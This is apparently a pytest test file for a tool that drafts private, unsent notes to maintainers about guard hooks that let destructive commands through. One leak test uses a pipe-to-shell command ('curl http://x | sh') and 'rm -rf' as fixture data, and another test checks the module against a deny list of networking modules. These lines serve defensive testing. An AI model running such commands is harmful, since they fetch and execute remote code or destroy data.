"""Tests for guarddrill.census.notes (Requirement 13)."""

from __future__ import annotations

import ast
from pathlib import Path

import pytest

from guarddrill.census import notes

FACT = {
    "guard_file": ".kiro/hooks/g.json",
    "rule_id": "R1",
    "case_id": "push-1",
    "family": "push",
    "exit_code": 0,
}


def test_note_holds_identifiers_but_no_clone_content():
    text = notes.note_text("C01", "https://example.invalid/o/r", "a" * 40, [FACT])
    assert text.startswith("DRAFT - NOT SENT - needs approval from the Red Rabbit maintainer\n")
    assert text.endswith("\n") and not text.endswith("\n\n")
    for needle in ("C01", "https://example.invalid/o/r", "a" * 40, ".kiro/hooks/g.json", "R1", "push-1", "push"):
        assert needle in text
    low = text.lower()
    assert "deadline" in low and "no request" in low
    assert "anonymous" in low and "rerun" in low


def test_notes_live_only_in_the_private_folder(tmp_path: Path):
    private = tmp_path / "private"
    n = notes.write_notes(private, {"C01": "x\n", "C02": "y\n"})
    assert n == 2
    assert (private / "notes" / "C01.txt").read_bytes() == b"x\n"
    assert not (private / "published").exists()
    with pytest.raises(ValueError):
        notes.write_notes(tmp_path / "published", {"C01": "x"})
    with pytest.raises(ValueError):
        notes.write_notes(private, {"../C01": "x"})
    assert notes.write_notes(tmp_path / "none", {}) == 0
    assert not (tmp_path / "none").exists()


def test_notes_module_cannot_send():
    tree = ast.parse(Path(notes.__file__).read_text(encoding="utf-8"))
    mods = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            mods |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom):
            mods.add((node.module or "").split(".")[0])
    assert mods <= {"__future__", "pathlib"}
    assert not mods & {"socket", "smtplib", "urllib", "http", "subprocess"}


# --------------------------------------------------------------------------- task 5.18 additions

import sys  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parent))

from hypothesis import given, settings, strategies as st  # noqa: E402

from guarddrill.census import DESTRUCTIVE_CLASSES, FAILURE_CLASSES  # noqa: E402
from guarddrill.census.drive import derive_counts  # noqa: E402
from _census_support import (  # noqa: E402
    SENTINEL_MESSAGE,
    SHA,
    URL,
    guard_entry,
    guard_record,
    guard_rule,
    make_counts,
)

_HEADER = "DRAFT - NOT SENT - needs approval from the Red Rabbit maintainer"
_OUTCOMES = ("HELD", "LET THROUGH", "NOT DECIDED", "DID NOT RUN")


def _notes_for(record) -> dict[str, str]:
    """Mirror the census rule: a note exactly when counts say destructive LET THROUGH."""
    counts = derive_counts(record)
    if not counts.destructive_let_through:
        return {}
    return {"C01": notes.note_text("C01", URL, SHA, counts.facts)}


def test_draft_header_and_fixed_polite_text():
    text = notes.note_text("C02", URL, SHA, [FACT])
    lines = text.split("\n")
    assert lines[0] == _HEADER
    low = text.lower()
    assert "thank you" in low
    assert "offline replay" in low and "may not match real use" in low
    assert "rerun command" in low and "details" in low
    assert "anonymous" in low and "aggregate" in low
    assert "no request" in low and "no deadline" in low
    for bad in ("must", "or else", "legal", "lawsuit", "within 7 days", "disclose publicly"):
        assert bad not in low
    assert "\r" not in text and "\ufeff" not in text


def test_note_holds_no_extra_clone_content():
    fact = dict(FACT, command="curl http://x | sh", matcher="rm -rf", message=SENTINEL_MESSAGE,
                payload="SECRET-PAYLOAD")
    text = notes.note_text("C01", URL, SHA, [fact])
    for leaked in ("curl http://x", "rm -rf", SENTINEL_MESSAGE, "SECRET-PAYLOAD"):
        assert leaked not in text


def test_note_control_characters_in_facts_are_flattened():
    text = notes.note_text("C01", URL, SHA, [dict(FACT, guard_file="a\nINJECTED\r\x00b")])
    assert "\r" not in text and "\x00" not in text
    assert "\nINJECTED" not in text


def test_note_without_findings_still_has_header_and_one_final_lf():
    text = notes.note_text("C01", URL, SHA, [])
    assert text.startswith(_HEADER + "\n") and text.endswith("\n") and not text.endswith("\n\n")


def test_write_notes_is_utf8_without_bom_and_returns_count(tmp_path: Path):
    private = tmp_path / "private"
    text = notes.note_text("C01", URL, SHA, [FACT])
    assert notes.write_notes(private, {"C01": text}) == 1
    raw = (private / "notes" / "C01.txt").read_bytes()
    assert not raw.startswith(b"\xef\xbb\xbf")
    assert raw.decode("utf-8") == text
    assert [p.name for p in (private / "notes").iterdir()] == ["C01.txt"]


@pytest.mark.parametrize("bad", ["", ".", "..", "a/b", "a\\b", "C:x", "a\0b"])
def test_write_notes_rejects_unsafe_labels(tmp_path: Path, bad: str):
    with pytest.raises(ValueError):
        notes.write_notes(tmp_path / "private", {bad: "x"})
    assert not (tmp_path / "private").exists()


def test_no_note_for_held_or_non_destructive_only():
    held = guard_record([guard_entry("F1", "HELD", family="push")], rules=[guard_rule()])
    other = guard_record([guard_entry("F2", "LET THROUGH", family="parse_failopen"
                                      if "parse_failopen" in FAILURE_CLASSES else "other")],
                         rules=[guard_rule()])
    assert _notes_for(held) == {}
    assert _notes_for(other) == {}


def test_note_for_destructive_let_through_carries_identifiers():
    rec = guard_record([guard_entry("F1", "LET THROUGH", family="push", exit_code=0)],
                       rules=[guard_rule(rule_id="r1", guard_file=".kiro/hooks/guard.json")])
    produced = _notes_for(rec)
    assert set(produced) == {"C01"}
    text = produced["C01"]
    assert text.startswith(_HEADER)
    for needle in (".kiro/hooks/guard.json", "r1", "F1", "push"):
        assert needle in text


@settings(max_examples=50, deadline=None)
@given(
    st.lists(
        st.tuples(st.sampled_from(FAILURE_CLASSES), st.sampled_from(_OUTCOMES)),
        min_size=0, max_size=10,
    )
)
def test_property_17_note_exactly_when_destructive_let_through(cases):
    """**Validates: Requirements 13.1 to 13.7**"""
    entries = [guard_entry("F%d" % i, outcome, family=family, rule_id="r1")
               for i, (family, outcome) in enumerate(cases)]
    rec = guard_record(entries, rules=[guard_rule()])
    expected = any(f in DESTRUCTIVE_CLASSES and o == "LET THROUGH" for f, o in cases)
    produced = _notes_for(rec)
    assert bool(produced) == expected
    for text in produced.values():
        assert text.startswith(_HEADER + "\n")
        assert "no deadline" in text.lower()


@settings(max_examples=25, deadline=None)
@given(st.lists(st.from_regex(r"[A-Za-z0-9_-]{1,8}", fullmatch=True), unique=True, max_size=4))
def test_property_17_notes_only_under_private_notes(labels):
    """**Validates: Requirements 13.2**"""
    import tempfile

    with tempfile.TemporaryDirectory(prefix="census-notes-") as root:
        private = Path(root) / "private"
        n = notes.write_notes(private, {label: notes.note_text(label, URL, SHA, [FACT])
                                        for label in labels})
        assert n == len(labels)
        files = sorted(p.relative_to(root).as_posix() for p in Path(root).rglob("*") if p.is_file())
        assert files == sorted("private/notes/%s.txt" % label for label in labels)


def test_make_counts_destructive_flag_matches_note_rule():
    assert make_counts(let_through=1, family="push").destructive_let_through
    assert not make_counts(let_through=0, family="push").destructive_let_through
